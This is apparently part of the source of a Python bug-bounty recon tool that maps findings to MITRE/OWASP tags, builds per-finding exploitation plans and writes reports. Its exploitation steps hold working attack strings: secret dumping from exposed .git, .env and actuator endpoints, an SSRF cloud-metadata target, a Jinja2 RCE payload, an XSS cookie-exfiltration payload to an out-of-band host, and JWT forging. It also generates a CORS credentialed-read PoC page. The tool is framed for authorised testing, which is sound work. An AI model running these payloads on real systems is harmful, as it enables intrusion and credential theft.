    "sqli":                ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-05"),
    "lfi":                 ("T1083 File & Directory Discovery", "A01:2021 Broken Access Control",   "WSTG-ATHZ-01"),
    "xxe":                 ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-INPV-07"),
    "open-redirect":       ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-CLNT-04"),
    "cors":                ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-CLNT-07"),
    "headers":             ("—",                                "A05:2021 Security Misconfig",      "WSTG-CONF-01"),
    "cve-fingerprint":     ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
    "outdated-lib":        ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
    "cache-poison":        ("T1190 Exploit Public-Facing App",  "A05:2021 Security Misconfig",      "WSTG-INPV-19"),
    "graphql":             ("T1190 Exploit Public-Facing App",  "API8:2023 Security Misconfig",     "WSTG-APIT-01"),
    "jwt":                 ("T1550 Use Alternate Auth Material","A07:2021 Auth Failures",           "WSTG-SESS-01"),
    "dns-takeover":        ("T1584.001 Compromise Domains",     "A05:2021 Security Misconfig",      "WSTG-CONF-10"),
    "s3":                  ("T1530 Data from Cloud Storage",    "A05:2021 Security Misconfig",      "WSTG-CONF-11"),
    "exposure":            ("T1592 Gather Victim Host Info",    "A05:2021 Security Misconfig",      "WSTG-CONF-04"),
    "tls":                 ("—",                                "A02:2021 Cryptographic Failures",  "WSTG-CRYP-01"),
    "dns-sec":             ("T1590 Gather Victim Network Info", "A05:2021 Security Misconfig",      "WSTG-INFO-02"),
    "cookies":             ("T1539 Steal Web Session Cookie",   "A07:2021 Auth Failures",           "WSTG-SESS-02"),
    "waf":                 ("T1590 Gather Victim Network Info", "—",                                "WSTG-INFO-10"),
    "idn-homoglyph":       ("T1583.001 Acquire Domains",        "—",                                "WSTG-CLNT-04"),
    "prototype-pollution": ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-11"),
    "race-condition":      ("T1190 Exploit Public-Facing App",  "A04:2021 Insecure Design",         "WSTG-BUSL-13"),
    "js-secrets":          ("T1552 Unsecured Credentials",      "A05:2021 Security Misconfig",      "WSTG-CONF-04"),
    "github":              ("T1593.003 Search Open Websites",   "A05:2021 Security Misconfig",      "WSTG-INFO-05"),
    "actuator":            ("T1552 Unsecured Credentials",      "A05:2021 Security Misconfig",      "WSTG-CONF-05"),
    "crlf":                ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-16"),
    "rce":                 ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-INPV-12"),
    "nosqli":              ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-05"),
    "access-bypass":       ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-ATHZ-02"),
    "missing-authz":       ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-ATHZ-01"),
    "api-surface":         ("T1595 Active Scanning",            "A01:2021 Broken Access Control",   "WSTG-CONF-06"),
    "broken-auth":         ("T1190 Exploit Public-Facing App",  "API2:2023 Broken Authentication",  "WSTG-ATHN-04"),
    "authz-bypass":        ("T1190 Exploit Public-Facing App",  "A01:2021 Broken Access Control",   "WSTG-ATHZ-02"),
    "mass-assignment":     ("T1190 Exploit Public-Facing App",  "API3:2023 Broken Object Property",  "WSTG-INPV-18"),
    "cve-feed":            ("T1595.002 Vulnerability Scanning", "A06:2021 Vulnerable Components",   "WSTG-INFO-09"),
}

def framework_for(category: str) -> dict:
    """Map a finding category to MITRE ATT&CK / OWASP Top-10 / OWASP WSTG tags."""
    mitre, owasp, wstg = FRAMEWORK_MAP.get((category or "").lower(),
        ("T1595 Active Scanning", "—", "WSTG-INFO-01"))
    return {"mitre": mitre, "owasp": owasp, "wstg": wstg}

def _exp(verdict, impact, steps, poc=None):
    return {"verdict": verdict, "impact": impact, "steps": steps, "poc": poc}

def exploitation_for(f: dict, domain: str) -> dict:
    """Return an exploitation plan for a finding. Steps are copy-paste ready and
    scoped to the finding's own URL — this is what you actually put in a report."""
    cat  = (f.get("category") or "").lower()
    url  = f.get("url") or f.get("host") or f"https://{domain}"
    ev   = (f.get("evidence") or f.get("snippet") or "").lower()
    path = urlparse(url).path.lower() if "://" in url else ""
    host = urlparse(url).netloc or domain

    # ── Exposures: branch on exactly what is exposed ──────────────────────────
    if cat == "exposure":
        if f.get("severity") == "Info" or path in BENIGN_PATHS:
            return _exp("no", "Public/benign file — informational only, not a standalone bounty.",
                ["Do not submit. Note it only as context (e.g. a path in robots.txt that reveals a hidden endpoint worth testing)."])
        if ".git" in path:
            return _exp("yes", "Full source-code & secret disclosure (often creds/keys in history).",
                [f'git-dumper {url.rsplit("/.git",1)[0]}/.git/ loot/   # or: wget -r {url}',
                 "cd loot && git log -p | grep -iE \"password|secret|api[_-]?key|token\"",
                 "Recover removed files: git checkout -- . ; review config/.env in history"])
        if ".env" in path:
            return _exp("yes", "Credential/API-key disclosure → pivot to the services those creds unlock.",
                [f'curl -s "{url}"',
                 "Extract KEY=VALUE pairs; validate each live key (AWS: aws sts get-caller-identity, etc.)",
                 "Report the leak AND any access the keys granted (that is the real impact)."])
        if "/metrics" in path:
            return _exp("manual", "Internal telemetry disclosure. Only report if it leaks internal "
                                  "hostnames, routes, tenant/user counts, or versions — raw counters alone are weak.",
                [f'curl -s "{url}" | grep -iE "host|url|route|path|target|addr|version|email" | sort -u',
                 "Screenshot any internal hostname / private IP / route it reveals.",
                 "Chain: if a Prometheus pushgateway, test unauth metric injection."])
        if "actuator" in path:
            return _exp("yes", "Spring Actuator: env secrets, heap dump with credentials, sometimes RCE via jolokia.",
                [f'curl -s "{url.rsplit("/actuator",1)[0]}/actuator/env" | jq . | grep -i "pass\\|secret\\|key"',
                 f'curl -s "{url.rsplit("/actuator",1)[0]}/actuator/heapdump" -o heap.bin && strings heap.bin | grep -i password',
                 "If /actuator/jolokia present: attempt MBean RCE (well-documented chain)."])
        if "swagger" in path or "openapi" in path or "/graphql" in path:
            return _exp("manual", "API surface disclosure → hunt broken-auth/IDOR on the documented routes.",
                [f'Open {url} and import the spec into Postman/Burp.',
                 "Call each endpoint unauthenticated and as a low-priv user; look for data you shouldn't see.",
                 "The reportable bug is the broken endpoint you find, not the spec itself."])
        if path.endswith(".map"):
            return _exp("manual", "Source map → recovers original client source (may reveal endpoints/keys/logic).",
                [f'curl -s "{url}" -o app.js.map && npx shuji app.js.map -o src/   # or source-map-explorer',
                 "Grep recovered source for api keys, internal endpoints, auth logic to attack."])
        return _exp("manual", "Reachable non-public resource — confirm it exposes data/function you shouldn't reach.",
            [f'curl -si "{url}"', "Demonstrate concrete sensitive content before reporting."])

    if cat == "cors":
        # Never auto-claim EXPLOITABLE: a reflected origin is only a real bug when
        # the endpoint returns per-user/credentialed data. That needs a logged-in
        # confirmation the scanner cannot do unauthenticated.
        return _exp("manual",
            "Cross-origin theft of authenticated data — ONLY if this endpoint returns "
            "credentialed/sensitive content. Same-origin reflection and public/health "
            "endpoints are NOT bugs; confirm with a logged-in session before reporting.",
            [f'Confirm reflection: curl -si -H "Origin: https://evil.example.com" "{url}" | grep -i access-control',
             "Log in, then open the generated CORS PoC HTML from another origin — does it read YOUR private data?",
             "Impact proof = screenshot of real victim/account data exfiltrated cross-origin. No private data = not reportable."], poc="cors")

    if cat == "open-redirect":
        return _exp("manual", "Phishing, and OAuth/SSO token theft when the param is an OAuth redirect_uri.",
            [f'Confirm 3xx to attacker host: curl -si "{url}"',
             "If it is an OAuth redirect_uri: chain to steal the auth code/token (that is the High-impact report).",
             "Otherwise frame it as credential-phishing; standalone open-redirect is often Low."])

    if cat == "ssrf":
        return _exp("manual", "Internal network / cloud-metadata access → credential theft → sometimes RCE.",
            [f'Inject your OOB listener: {url}  (watch interactsh/Collaborator for a hit)',
             "On a hit, target cloud metadata: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
             "Escalate with gopher:// to hit internal services; report the internal resource you actually reached."])

    if cat == "idor":
        return _exp("manual", "Cross-account data access/modification (OWASP API1) — classic High/Critical.",
            [f'As user A, note the object id at {url}.',
             'As user B (different token), request A\'s id: curl -si -H "Authorization: Bearer <TOKEN_B>" "<url>/<A_id>"',
             "Impact proof = user B successfully reads/edits user A's data. Two accounts required."])

    if cat == "ssti":
        return _exp("yes", "Server-side template injection → RCE on most engines.",
            [f'Re-confirm the computed product is reflected (not the literal payload): curl -s "{url}"',
             "Identify the engine: {{7*7}}=49 Jinja2/Twig · ${7*7}=49 Freemarker/Spring · <%= 7*7 %>=49 ERB",
             "Jinja2 RCE: {{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
             "Automate with tplmap / SSTImap; put the `id` command output in the report as proof."])

    if cat == "xss":
        stored = "stored" in (f.get("title", "") + ev).lower()
        return _exp("manual",
            "Session/credential theft, actions-as-victim, or ATO when it fires in an authed/admin view.",
            [f'Reflect a unique marker first (no alert): curl -s "{url}" | grep -o "zzmarkerzz"  # prove the sink',
             "Confirm execution in a real browser; context decides the payload "
             "(HTML: <svg onload=...> · attribute: \"><svg/onload=...> · JS string: ';alert(1)//).",
             "Impact PoC (not alert(1)): <img src=x onerror=\"fetch('https://OOB?c='+btoa(document.cookie))\">",
             ("Stored: show it executes for a DIFFERENT user/session than the one who injected it."
              if stored else "If reflected, check it is not Self-XSS — it must fire without the victim pasting anything.")])

    if cat == "graphql":
        return _exp("manual", "Schema disclosure → find unauth mutations / IDOR; batching → brute/rate-limit bypass.",
            ['Dump schema, then enumerate mutations and sensitive queries.',
             "Call them unauthenticated / as low-priv; the reportable bug is the exposed operation, not introspection itself."])

    if cat == "jwt":
        if "none" in ev or "alg:none" in (f.get("title","").lower()):
            return _exp("yes", "Auth bypass / full account takeover via unsigned token.",
                ['Decode the JWT, set header alg to "none", strip the signature, set sub/role to a victim/admin.',
                 "Replay it; if accepted you have ATO. That acceptance is the proof."])
        return _exp("manual", "Potential key confusion / weak-secret signing.",
            ["If HS256: hashcat -m 16500 <jwt> rockyou.txt to crack the secret, then forge.",
             "If RS256: test HS256 key-confusion with the public key as HMAC secret."])

    if cat == "dns-takeover":
        return _exp("yes", "Subdomain takeover → serve attacker content on a trusted subdomain (cookie theft, phishing, OAuth).",
            [f'Claim the dangling service named in the CNAME for {host}.',
             "Host a proof page; screenshot your content served on the victim subdomain."])

    if cat == "s3":
        det = (f.get("detail") or "").lower()
        # A private (403) bucket is NOT exploitable — only flag public reads.
        if "publicly readable" in det or f.get("severity") == "Critical":
            return _exp("yes", "Public cloud bucket read (and sometimes write) — data disclosure / content injection.",
                [f'aws s3 ls s3://<bucket> --no-sign-request',
                 "aws s3 cp s3://<bucket>/<object> . --no-sign-request   # prove read",
                 "Test write: aws s3 cp evil.txt s3://<bucket>/ --no-sign-request (only if write is in scope)."])
        return _exp("no", "Bucket name resolves but access is denied (403) — the bucket is private. "
                          "Informational: confirms naming, not a standalone bug.",
            ["Re-test periodically / with other regions; only reportable if it becomes readable or writable."])

    if cat == "cache-poison":
        return _exp("manual", "Persistent XSS/redirect served to other users via the shared cache.",
            [f'Confirm your injected Host reflects AND the response is cached (X-Cache/Age).',
             "Prove it poisons a victim: request without your header shows your payload (use a safe marker, not real XSS)."])

    if cat in ("outdated-lib","cve-fingerprint"):
        return _exp("manual", "Known-CVE exposure — impact depends on reachable sink.",
            [f'Confirm the exact version at {url}.',
             "Find the matching public PoC for that CVE and demonstrate it against a reachable path.",
             "Report only with a working PoC — a version banner alone is usually informational."])

    if cat == "headers":
        # Missing headers are NOT a standalone bounty (triagers reject them).
        # Verdict stays "no" so they don't pollute the chase-list — but if frame
        # protection is absent we still hand over a clickjacking PoC + how to check,
        # since that's the one path that could become real with a framable action.
        clickjack = ("x-frame-options" in ev) and ("content-security-policy" in ev)
        if clickjack:
            return _exp("no", "Hardening gap. Clickjacking is only reportable if a SENSITIVE state-changing "
                              "action can be framed — otherwise triagers reject it.",
                ["Open the generated clickjacking PoC HTML; does the page frame?",
                 "Find a sensitive one-click action (delete, transfer, change email) that works framed.",
                 "Only THEN is it reportable — bare 'missing X-Frame-Options' is not."], poc="clickjack")
        csp_absent = "content-security-policy" in ev
        steps = [f'Confirm which headers are absent: curl -sI "{url}"']
        if csp_absent:
            steps.append("No CSP means an injection here isn't mitigated — go HUNT a reflected/stored "
                         "XSS on this host; the XSS is the bug, missing-CSP is just why it works.")
        steps.append("Do not submit the missing header alone — it's rejected as a hardening gap.")
        return _exp("no", "Missing security headers are hardening gaps; not an independently rewardable bug.",
            steps)

    if cat in ("tls","dns-sec","cookies","waf","idn-homoglyph"):
        return _exp("no", "Best-practice / hardening finding — generally out of scope or non-paying on its own.",
            ["Do not submit standalone; mention only as context inside a real vulnerability report."])

    return _exp("manual", "Validate and demonstrate concrete impact before reporting.",
        [f'Reproduce: {f.get("command") or url}'])

def generate_poc_files(findings: list, domain: str, out_dir: Path):
    """Write real PoC artifacts (clickjacking / CORS) the user can open in a browser."""
    poc_dir = out_dir / "poc"
    made = False
    for f in findings:
        exp = f.get("exploit") or {}
        kind = exp.get("poc")
        url = f.get("url") or f"https://{domain}"
        if kind == "clickjack":
            poc_dir.mkdir(parents=True, exist_ok=True); made = True
            p = poc_dir / f"clickjacking_{urlparse(url).netloc or domain}.html"
            p.write_text(f"""<!doctype html><html><head><meta charset="utf-8">
<title>Clickjacking PoC — {url}</title></head><body>
<h3>Clickjacking PoC for {url}</h3>
<p>If the target renders below, it lacks frame protection. Overlay a lure over a
sensitive button to prove UI-redress. Only a report if a sensitive action is framable.</p>
<iframe src="{url}" width="1000" height="700" style="opacity:0.5;border:2px solid red"></iframe>
</body></html>""", encoding="utf-8")
            f["poc_file"] = str(p)
        elif kind == "cors":
            poc_dir.mkdir(parents=True, exist_ok=True); made = True
            p = poc_dir / f"cors_{urlparse(url).netloc or domain}.html"
            p.write_text(f"""<!doctype html><html><head><meta charset="utf-8">
<title>CORS exfil PoC — {url}</title></head><body>
<h3>CORS credentialed-read PoC for {url}</h3>
<pre id="out">running…</pre>
<script>
// Host this on an attacker origin, open it while logged into the target.
fetch("{url}", {{credentials:"include"}})
  .then(r => r.text())
  .then(d => {{ document.getElementById('out').textContent = d.slice(0,2000);
               /* real attacker would POST d to their server */ }})
  .catch(e => document.getElementById('out').textContent = "blocked: " + e);
</script></body></html>""", encoding="utf-8")
            f["poc_file"] = str(p)
    return poc_dir if made else None

def attach_exploitation(result: ScanResult, domain: str, out_dir: Path):
    for f in result.findings:
        f["exploit"] = exploitation_for(f, domain)
        f["framework"] = framework_for(f.get("category") or f.get("type") or "")
    generate_poc_files(result.findings, domain, out_dir)

def generate_markdown(result: ScanResult, out_path: Path):
    sev_counts = {}
    for f in result.findings:
        s = f.get("severity","Info")
        sev_counts[s] = sev_counts.get(s,0) + 1

    lines = [
        f"# Bounty Recon Report — {result.target}",
        f"",
        f"| | |",f"|---|---|",
        f"| **Generated** | {result.timestamp} |",
        f"| **Tool** | bounty_recon.py v{VERSION} |",
        f"| **Vantage** | Open internet, no proxy, read-only |",
        f"","---","",
        "## Executive Summary","",
        "| Severity | Count |","|----------|-------|",
    ]
    for sev in ["Critical","High","Medium","Low","Info"]:
        c = sev_counts.get(sev,0)
        lines.append(f"| {SEV_EMOJI.get(sev,'')} **{sev}** | {c} |")
    lines += [f"| ✅ Passed | {len(result.passed)} |",""]

    if result.waf_detected:
        lines += ["## WAF Detection",""]
        for host, waf in result.waf_detected.items():
            if waf.get("vendor"):
                lines.append(f"- `{host}`: **{waf['vendor']}** (confidence: {waf['confidence']})")
                for tip in waf.get("bypass_tips",[])[:3]:
                    lines.append(f"  - Bypass tip: {tip}")
        lines += [""]

    if result.subdomains:
        lines += ["## Discovered Subdomains",""]
        for s in result.subdomains[:50]: lines.append(f"- `{s}`")
        if len(result.subdomains) > 50: lines.append(f"- *... and {len(result.subdomains)-50} more*")
        lines += [""]

    if result.live_hosts:
        lines += ["## Live Hosts","","| URL | Status | Server |","|-----|--------|--------|"]
        for h in result.live_hosts:
            lines.append(f"| `{h['url']}` | {h['status']} | `{h.get('server','?')}` |")
        lines += [""]

    if result.technologies:
        lines += ["## Technologies Detected",""]
        for host, techs in result.technologies.items():
            lines.append(f"- `{host}`: {', '.join(techs)}")
        lines += [""]

    if result.parameters:
        lines += ["## Mined Parameter Names (from live + Wayback)","",
                  "> Use as custom wordlist for ffuf / param-miner",""]
        lines.append("```")
        lines.extend(result.parameters[:100])
        lines.append("```")
        lines += [""]

    if result.routes:
        lines += ["## Discovered Application Routes",""]
        for r in result.routes[:40]: lines.append(f"- `{r}`")
        lines += [""]

    if result.endpoints:
        lines += ["## Extracted API Endpoints",""]
        for ep in result.endpoints[:50]: lines.append(f"- `{ep}`")
        lines += [""]

    if result.oauth_params:
        lines += ["## OAuth Callbacks & Redirect Targets",""]
        for oa in result.oauth_params[:40]: lines.append(f"- `{oa}`")
        lines += [""]

    if result.ai_triage:
        confirmed = [t for t in result.ai_triage if t.get("decision") == "CONFIRMED"]
        lines += ["## 🤖 AI Triage — Confirmed (submit these)", ""]
        if not confirmed:
            lines += ["_No findings survived AI triage as confirmed._", ""]
        for i, t in enumerate(sorted(confirmed, key=lambda x: -x.get("cvss",0)), 1):
            lines += [
                f"### {i}. {t.get('report_title') or t.get('title','?')}",
                "",
                f"**Final severity:** {t.get('final_severity','?')} | **CVSS:** {t.get('cvss',0):.1f} "
                f"`{t.get('cvss_vector','')}` | **Bounty est:** {t.get('bounty_estimate','?')}  ",
                f"**Target:** `{t.get('url','')}`  ",
                "", t.get("summary",""), "",
                f"**Business impact:** {t.get('business_impact','')}", "",
            ]
            if t.get("repro_steps"):
                lines += ["**Reproduction:**", "```"] + [str(s) for s in t["repro_steps"]] + ["```", ""]
            if t.get("commands"):
                lines += ["**Commands:**", "```bash"] + [str(c) for c in t["commands"][:5]] + ["```", ""]
            if t.get("remediation"):
                lines += [f"**Remediation:** {t['remediation']}", ""]
            lines += ["---", ""]

    if result.ai_plan:
        lines += ["## 🤖 AI Attack Plan", "", result.ai_plan, ""]

    if result.ai_analysis:
        lines += ["## 🧠 AI Deep Analysis — gaps & final review", "",
                  "_The AI reviewed the whole scan for what the deterministic modules "
                  "may have missed. Leads are unproven — verify before reporting._", "",
                  result.ai_analysis, ""]

    # Report-worthiness triage: what actually has an exploit path vs. pure noise
    if any(f.get("exploit") for f in result.findings):
        worthy = [f for f in result.findings if (f.get("exploit") or {}).get("verdict") in ("yes","manual")]
        noise  = [f for f in result.findings if (f.get("exploit") or {}).get("verdict") == "no"]
        lines += ["## 🎯 Report Triage — chase these (the rest are hardening noise)", "",
                  f"- ✅/🔶 **{len(worthy)}** findings have an exploitation path worth pursuing",
                  f"- ⛔ **{len(noise)}** are hardening/informational — do **not** submit standalone", ""]
        for f in sorted(worthy, key=lambda x: SEV_ORDER.get(x.get("severity","Info"),4)):
            exp = f["exploit"]
            lines.append(f"- {VERDICT_LABEL.get(exp['verdict'],'')} · **[{f.get('severity','')}]** "
                         f"{f.get('title') or f.get('detail','')} — `{f.get('url') or f.get('host','')}`")
        lines += [""]

    lines += ["## Findings",""]
    sorted_f = sorted(result.findings, key=lambda f: SEV_ORDER.get(f.get("severity","Info"),4))
    for i, f in enumerate(sorted_f, 1):
        sev = f.get("severity","Info")
        title = f.get("title") or f.get("detail") or f.get("header","") or "Finding"
        url   = f.get("url") or f.get("host","")
        lines += [f"### {i}. {SEV_EMOJI.get(sev,'')} [{sev}] {title}","",f"**Severity:** {sev}  "]
        if url: lines.append(f"**Target:** `{url}`  ")
        cat = f.get("category","")
        if cat: lines.append(f"**Category:** `{cat}`  ")
        lines.append("**Tool:** `bounty_recon`  ")
        ev = f.get("evidence") or f.get("snippet") or f.get("detail","")
        if ev: lines += ["**Evidence:**","```",ev[:300],"```"]
        if f.get("command"): lines += ["**Reproduce:**","```bash",f["command"],"```"]
        exp = f.get("exploit")
        if exp:
            lines += ["", f"**Report verdict:** {VERDICT_LABEL.get(exp['verdict'],'')}  ",
                      f"**Impact:** {exp['impact']}  ", "**Exploitation / PoC:**"]
            lines += [f"{n}. {s}" for n, s in enumerate(exp["steps"], 1)]
            if f.get("poc_file"):
                lines.append(f"\n> 📎 PoC file generated: `{f['poc_file']}`")
        if f.get("remediation"): lines.append(f"**Remediation:** {f['remediation']}")
        fw = f.get("framework") or {}
        fwp = [v for v in [fw.get("mitre"), fw.get("owasp"), fw.get("wstg")] if v and v != "—"]
        if fwp: lines.append(f"**Framework:** {' · '.join(fwp)}")
        lines += [""]

    lines += ["## Passed Checks","","```"] + result.passed[:80] + ["```","",
              "---",f"*bounty_recon.py v{VERSION} — read-only passive scanner — use on authorised targets only*"]
    out_path.write_text("\n".join(lines), encoding="utf-8")

def generate_json(result: ScanResult, out_path: Path):
    out_path.write_text(json.dumps(asdict(result), indent=2, ensure_ascii=False), encoding="utf-8")


def combine_reports(src_dir: Path, out_dir: Path, stem: str,
                    html: bool = True, sarif: bool = False, only: list = None,
                    ai: tuple = None):
    """Merge *.json scan reports in src_dir into ONE combined report.
    Findings are tagged with their host and de-duplicated; recon lists are unioned.
    FP policy is inherited from the source reports (run per-host with --confirmed-only).
    `only` = list of file stems to include (others ignored) — so an EVERYTHING run
    merges exactly its own output, not stale reports in the dir.
    `ai` = (provider, model): run ONE AI pass (triage + plan + deep analysis) over the
    COMBINED findings, so the report shows a single stitched analysis — not per-host."""
    out_dir.mkdir(parents=True, exist_ok=True)
    only_set = set(only or [])
    files = sorted(p for p in src_dir.glob("*.json")
                   if not p.name.startswith(stem) and "combined" not in p.name
                   and (not only_set or p.stem in only_set))
    if not files:
        RAW.print(f"  [yellow]No *.json reports found in {src_dir}[/yellow]"
                  if HAS_RICH else f"  No *.json reports found in {src_dir}")
        return
    merged = ScanResult(target="")
    hosts, seen = [], set()
    subs, lives, eps, params = set(), [], set(), set()
    waf, ai_parts, plan_parts = {}, [], []
    for fp in files:
        try:
            data = json.loads(fp.read_text(encoding="utf-8"))
        except Exception:
            continue
        host = data.get("target") or fp.stem
        if host not in hosts:
            hosts.append(host)
        subs.update(data.get("subdomains") or [])
        for lh in (data.get("live_hosts") or []):
            if lh not in lives: lives.append(lh)
        eps.update(data.get("endpoints") or [])
        params.update(data.get("parameters") or [])
        waf.update(data.get("waf_detected") or {})
        if data.get("ai_analysis"):
            ai_parts.append(f"### {host}\n\n{data['ai_analysis']}")
        if data.get("ai_plan"):
            plan_parts.append(f"### {host}\n\n{data['ai_plan']}")
        for f in (data.get("findings") or []):
            f = dict(f)
            f["host"] = host
            key = (host, f.get("category"), f.get("title"), f.get("url"))
            if key in seen:
                continue
            seen.add(key)
            # make the host obvious in the single report
            if host and host not in (f.get("title") or ""):
                f["title"] = f"[{host}] {f.get('title','')}".strip()
            merged.findings.append(f)
    merged.target = f"{len(hosts)} hosts — " + ", ".join(hosts)
    merged.subdomains = sorted(subs)
    merged.live_hosts = lives
    merged.endpoints = sorted(eps)
    merged.parameters = sorted(params)
    merged.waf_detected = waf
    merged.ai_analysis = ("\n\n---\n\n".join(ai_parts)) if ai_parts else ""
    merged.ai_plan = ("\n\n---\n\n".join(plan_parts)) if plan_parts else ""
    sev = lambda s: sum(1 for f in merged.findings if f.get("severity") == s)
    merged.summary = {"total": len(merged.findings), "critical": sev("Critical"),
                      "high": sev("High"), "medium": sev("Medium"),
                      "low": sev("Low"), "passed": 0}
    # ONE AI pass over the COMBINED findings (triage + plan + deep analysis), so the
    # final report carries a single stitched analysis rather than per-host fragments.
    if ai and merged.findings:
        provider, model = ai
        RAW.print(f"\n[bold magenta]▶ AI analysis over the combined result ({provider}/{model})…[/bold magenta]"
                  if HAS_RICH else f"\n> AI analysis over combined result ({provider}/{model})…")
        try:
            merged.ai_triage = run_ai_triage(merged.findings, provider, model, "Medium")
        except Exception:
            pass
        try:
            merged.ai_plan = ai_attack_plan(merged.target, merged.findings, provider, model)
        except Exception:
            pass
        try:
            merged.ai_analysis = ai_deep_analysis(merged, provider, model)
        except Exception:
            pass
        ui._clear_status()
    md = out_dir / f"{stem}.md"
    generate_markdown(merged, md)
    generate_json(merged, out_dir / f"{stem}.json")
    RAW.print(f"\n📄 Combined report ({len(hosts)} hosts, {len(merged.findings)} findings): {md}")
    if html:
        generate_html(merged, out_dir / f"{stem}.html")
        RAW.print(f"📄 HTML    : {out_dir / (stem + '.html')}")
    if sarif:
        generate_sarif(merged, out_dir / f"{stem}.sarif")

# SARIF severity → level mapping (code-scanning ingestion).
_SARIF_LEVEL = {"Critical": "error", "High": "error",
                "Medium": "warning", "Low": "note", "Info": "note"}

def build_sarif(result: ScanResult) -> dict:
    """Build a SARIF 2.1.0 log from a ScanResult (pure; no I/O)."""
    rules, rule_index = [], {}
    results = []
    for f in result.findings:
        sev = f.get("severity", "Info")
        title = f.get("title") or f.get("header") or f.get("detail") or f.get("category", "finding")
        category = f.get("category", "general") or "general"
        rule_id = category
        if rule_id not in rule_index:
            rule_index[rule_id] = len(rules)
            rules.append({
                "id": rule_id,
                "name": "".join(w.capitalize() for w in re.split(r"[^A-Za-z0-9]+", rule_id) if w) or "Finding",
                "shortDescription": {"text": f"bounty_recon {category} findings"},
                "defaultConfiguration": {"level": _SARIF_LEVEL.get(sev, "note")},
            })
        message = title
        detail = f.get("detail") or f.get("evidence")
        if detail:
            message = f"{title} — {detail}"
        res = {
            "ruleId": rule_id,
            "ruleIndex": rule_index[rule_id],
            "level": _SARIF_LEVEL.get(sev, "note"),
            "message": {"text": message},
            "properties": {"severity": sev, "category": category,
                           "remediation": f.get("remediation", "")},
        }
        url = f.get("url") or f.get("host")
        if url:
            res["locations"] = [{"physicalLocation":
                                 {"artifactLocation": {"uri": url}}}]
        results.append(res)
    return {
        "$schema": "https://json.schemastore.org/sarif-2.1.0.json",
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {
                "name": "bounty_recon.py",
                "version": VERSION,
                "informationUri": "https://github.com/ikatsento/bugbounty",
                "rules": rules,
            }},
            "results": results,
        }],
    }

def generate_sarif(result: ScanResult, out_path: Path):
    out_path.write_text(json.dumps(build_sarif(result), indent=2, ensure_ascii=False),
                        encoding="utf-8")

def dedup_findings(findings: list) -> list:
    """Collapse exact-duplicate findings (same severity+category+title+url)."""
    seen, out = set(), []
    for f in findings:
        key = (f.get("severity",""), f.get("category",""),
               f.get("title") or f.get("detail") or f.get("header",""),
               f.get("url") or f.get("host",""))
        if key in seen:
            continue
        seen.add(key)
        out.append(f)
    return out

def generate_html(result: ScanResult, out_path: Path):
    """Self-contained, interactive HTML dashboard (no external assets).

    Severity donut, stat tiles, live filter/search, collapsible finding cards
    with copy buttons, and recon sections (subdomains / hosts / tech / params /
    WAF / AI attack plan). Pure inline CSS + vanilla JS — opens anywhere offline.
    """
    import html as _html
    import json as _json

    C = {"Critical": "#ff4d6d", "High": "#ff8c42", "Medium": "#ffd23f",
         "Low": "#4da6ff", "Info": "#8b95a7"}

    def esc(x):
        return _html.escape(str(x if x is not None else ""))

    sev_counts = {s: 0 for s in ["Critical", "High", "Medium", "Low", "Info"]}
    for f in result.findings:
        s = f.get("severity", "Info")
        sev_counts[s] = sev_counts.get(s, 0) + 1
    total = len(result.findings)
    actionable = sev_counts["Critical"] + sev_counts["High"] + sev_counts["Medium"]

    sorted_f = sorted(result.findings,
                      key=lambda f: SEV_ORDER.get(f.get("severity", "Info"), 4))

    # ── severity donut (inline SVG, conic via stroke-dasharray) ──────────────
    R, CIRC = 54, 2 * 3.14159265 * 54
    donut_segs, offset = [], 0.0
    for s in ["Critical", "High", "Medium", "Low", "Info"]:
        n = sev_counts[s]
        if n == 0 or total == 0:
            continue
        frac = n / total
        seg = frac * CIRC
        donut_segs.append(
            f'<circle r="{R}" cx="80" cy="80" fill="none" stroke="{C[s]}" '
            f'stroke-width="22" stroke-dasharray="{seg:.2f} {CIRC - seg:.2f}" '
            f'stroke-dashoffset="{-offset:.2f}" transform="rotate(-90 80 80)">'
            f'<title>{s}: {n}</title></circle>')
        offset += seg
    donut = (f'<svg viewBox="0 0 160 160" width="160" height="160" class="donut">'
             f'<circle r="{R}" cx="80" cy="80" fill="none" stroke="#242a36" stroke-width="22"/>'
             f'{"".join(donut_segs)}'
             f'<text x="80" y="74" text-anchor="middle" class="donut-num">{total}</text>'
             f'<text x="80" y="94" text-anchor="middle" class="donut-lab">findings</text>'
             f'</svg>')

    legend = "".join(
        f'<button class="leg" data-sev="{s}"><span class="dot" style="background:{C[s]}"></span>'
        f'{s}<b>{sev_counts[s]}</b></button>'
        for s in ["Critical", "High", "Medium", "Low", "Info"])

    # ── stat tiles ───────────────────────────────────────────────────────────
    def tile(num, lab, accent="#6ea8fe"):
        return (f'<div class="tile"><div class="tile-n" style="color:{accent}">{num}</div>'
                f'<div class="tile-l">{esc(lab)}</div></div>')
    tiles = "".join([
        tile(len(result.subdomains), "Subdomains", "#6ea8fe"),
        tile(len(result.live_hosts), "Live hosts", "#4dd4ac"),
        tile(actionable, "Actionable", "#ff8c42"),
        tile(len(result.parameters), "Params mined", "#c792ea"),
        tile(len(result.passed), "Checks passed", "#4dd4ac"),
    ])

    # ── finding cards ─────────────────────────────────────────────────────────
    cards = []
    for i, f in enumerate(sorted_f, 1):
        sev = f.get("severity", "Info")
        title = f.get("title") or f.get("detail") or f.get("header", "") or "Finding"
        url = f.get("url") or f.get("host", "")
        ev = f.get("evidence") or f.get("snippet") or f.get("detail", "")
        cmd = f.get("command", "")
        rem = f.get("remediation", "")
        cat = f.get("category", "") or f.get("type", "")
